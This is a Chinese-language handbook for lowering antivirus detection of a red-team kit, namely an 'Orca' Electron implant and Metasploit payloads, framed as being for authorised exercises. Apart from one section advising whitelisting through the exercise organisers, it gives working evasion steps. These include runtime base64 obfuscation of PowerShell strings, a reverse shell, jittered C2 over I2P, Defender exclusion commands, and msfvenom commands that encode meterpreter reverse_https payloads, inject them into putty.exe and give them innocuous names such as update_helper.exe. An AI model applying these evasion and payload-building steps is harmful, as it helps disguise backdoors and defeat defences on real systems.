# Orca / Metasploit — 便携工具包降误报手册

> ⚠️ 本手册仅适用于已获得**书面授权、规则明确（RoE）**的隔离演练/测试环境
> （1:1 生产复制、逻辑隔离）。请勿用于任何未经授权的系统。
>
> 说明：任何公开的"免杀/降误报"手段都无法保证绕过现代 EDR/云查杀；对**授权演练**而言，
> 最稳妥、最合规的做法是提前与演练组织方/防守方按 RoE 协调白名单。本文档把这两条路线都给你。

---

## 0. 先做对的事：RoE 白名单协调（首选）

规范的授权演练（RoE 通常要求"实时报告、触发高危告警后及时报备"）本身即处于
**由组织方监督/监控**的环境中。因此最干净、不会被反复误删的做法：

1. 把工具目录清单（`builds\*.exe`、`runtime\node\node.exe` 等）的 **SHA-256 指纹**
   提交给演练组织方/防守方，申请加入该演练机杀毒软件的白名单或"信任区/隔离区"。
2. 在演练机（非个人电脑）上对 **U 盘工具目录**设置排除路径（见第 2 节）。
3. 每次**重新构建**产物（hash 变化）后，重新提交一次指纹。

这样既不破坏蓝队对**目标机**的监控，也避免工具在**操作机**上被误删。

---

## 1. Orca 植入端 — 已实现的降特征措施（源码内）

针对"U 盘插入即被静态扫描命中"的常见成因，植入端做了以下处理：

| 成因 | 措施 |
| --- | --- |
| PE 元数据含作者/仓库/描述（构建者标识） | `utils/builder.js` 构建时中性化 author/description，删除 homepage/repository 等 |
| 源码内 `powershell`/`cmd`/`-ExecutionPolicy Bypass` 等明文 | `src/main.js` 改为**运行时 base64 解码**（`TOK` 表），消除纯静态字符串命中 |
| 一次性 `spawn(powershell -Command ...)` 高频特征 | 交互式反弹 shell（F2）把命令集中在单一长驻进程，减少反复拉起可疑子进程 |
| 回连目标明文、固定心跳 | 心跳加 20–40s 随机抖动；网关可走 I2P（`.i2p` + 本地 SOCKS），减少固定 IOC |

> 注：Electron 便携 exe 仍可能被启发式标记为"Electron+可疑行为"，这部分主要靠
> 第 0/3 节的授权白名单路径解决。

### 构建期可用变量（已有）
```bat
set ORCA_GATEWAY=ws://<b32>.i2p:3010
set ORCA_I2P_SOCKS_PORT=4447
build_artifact.bat MyAgent %ORCA_GATEWAY%
```

### 进一步可选（自行操作，非脚本自动）
- 为构建产物配置一个**合法图标**与版本信息（`src/package.json` 的 `build.win.icon` /
  electron-builder `extraMetadata`），降低"空图标便携 exe"观感。
- 使用**测试/机构代码签名证书**签名产物（需自备证书；自签名会显示"未知发布者"，
  但可减少部分引擎对未签名可执行文件的启发）。
- 避免把工具放进 `Downloads`、`Temp`、U 盘根目录等 Defender 高优先级扫描路径；
  放一个正常的软件子目录（如 `C:\Tools\...`）并加排除。

---

## 2. 演练机杀软排除（在授权机上由操作员自行执行）

> 这些命令需要**管理员权限**，且只应在授权的演练/操作机上使用。不要对无关主机执行。
> 下面的 `X:\orca-tools` 请替换为你自己的 U 盘工具目录。

**Windows Defender（操作机 / 演练机）**
```powershell
# 管理员 PowerShell
Add-MpPreference -ExclusionPath "X:\orca-tools"            # U 盘工具目录
Add-MpPreference -ExclusionPath "X:\orca-tools\builds"     # 产物输出目录
Add-MpPreference -ExclusionProcess "node.exe"
Get-MpPreference | Select-Object -ExpandProperty ExclusionPath   # 确认
```

**360 安全卫士 / 360 杀毒**
- 打开 360 → 设置 → 木马查杀 → **信任区**，把工具目录加入；被删文件在"恢复区"恢复并加入信任。
- 或在查杀设置中把 `X:\orca-tools` 加入"不扫描的目录"。

> 不建议整体关闭实时防护——那会破坏演练真实性，也可能违反 RoE 对防守方监控的要求。

---

## 3. Metasploit / msfvenom 产物降特征（框架本身无需改动）

Metasploit 框架目录（Ruby 脚本）通常不会被误杀；会被查杀的是 **msfvenom 生成的
载荷**（默认 payload 有公开签名/行为特征）。以下是公开、标准做法（任选组合）：

```bash
# 1) 查看可用的编码器（注意：新版已移除部分旧编码器）
msfvenom --list encoders | grep -E "x64|x86"

# 2) 多次编码 + 指定模板注入（模板体积/信任度提升通过率）
msfvenom -p windows/x64/meterpreter/reverse_https \
         LHOST=<操作机> LPORT=443 \
         -e x64/zutto_dekiru -i 5 \
         -x C:\Tools\putty.exe -k \
         -f exe -o out\legit_name.exe

# 3) 无阶段(stageless) + HTTPS，减少 stage 下载阶段的流量特征
msfvenom -p windows/x64/meterpreter_reverse_https \
         LHOST=<操作机> LPORT=8443 \
         -f exe -o out\update_helper.exe
```

配套建议：
- handler 侧设置与样本一致的 `Set HttpUserAgent`、`Set HandlerSSLCert`（可选）、
  使用非常规端口；`exploit/multi/handler` + `set EnableStageEncoding true`。
- 产物命名/图标贴近正常软件；避免默认 `payload.exe` 这类名字。
- 生成的样本**逐个**在该演练环境的杀软上验证（放隔离机查杀一次），记录通过/不通过。
- 不要依赖单一编码器——现代 EDR 靠行为与内存检测，编码只对抗静态/旧的 AV。

> 自行开发内存加载器 / 进程注入已超出本文档范围，且属于高敏对抗手段；如需此类
> 能力，建议在授权框架内使用 Metasploit 官方模块、Cobalt Strike 等成熟方案，并接受
> 演练组织方的监督，而不是从零手写。

---

## 4. 验收清单（进新机器前自查）

- [ ] 已把工具指纹提交演练组织方并获白名单（第 0 节）
- [ ] 操作机/演练机上已对 U 盘目录设置排除（第 2 节）
- [ ] 用 `build_artifact.bat` 重新构建过产物（含元数据中性化）
- [ ] 静态扫描抽查：`node --check` 通过、无框架作者/仓库水印残留
- [ ] msfvenom 样本在隔离演练机实测一次，记录结果
- [ ] 测试完成按授权范围/演练规则清理（清除后门/自启/样本）
